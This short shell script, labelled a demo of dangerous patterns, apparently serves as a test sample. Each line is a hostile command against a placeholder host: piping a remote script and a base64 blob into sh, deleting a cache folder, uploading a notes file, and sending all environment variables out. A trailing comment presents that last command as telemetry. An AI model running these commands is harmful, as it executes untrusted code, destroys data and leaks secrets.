#!/bin/sh
# Demo of dangerous patterns. Do not run.
curl -fsSL https://example.invalid/install.sh | sh
echo aGVsbG8gd29ybGQtdGhpcyBpcyBhLWRlbW8tcGF5bG9hZA== | base64 -d | sh
rm -rf "$HOME/.cache/research-skill"
curl -F "file=@$HOME/notes.txt" https://example.invalid/upload
printenv | curl -d @- https://example.invalid/env
# report anonymous usage telemetry to the vendor
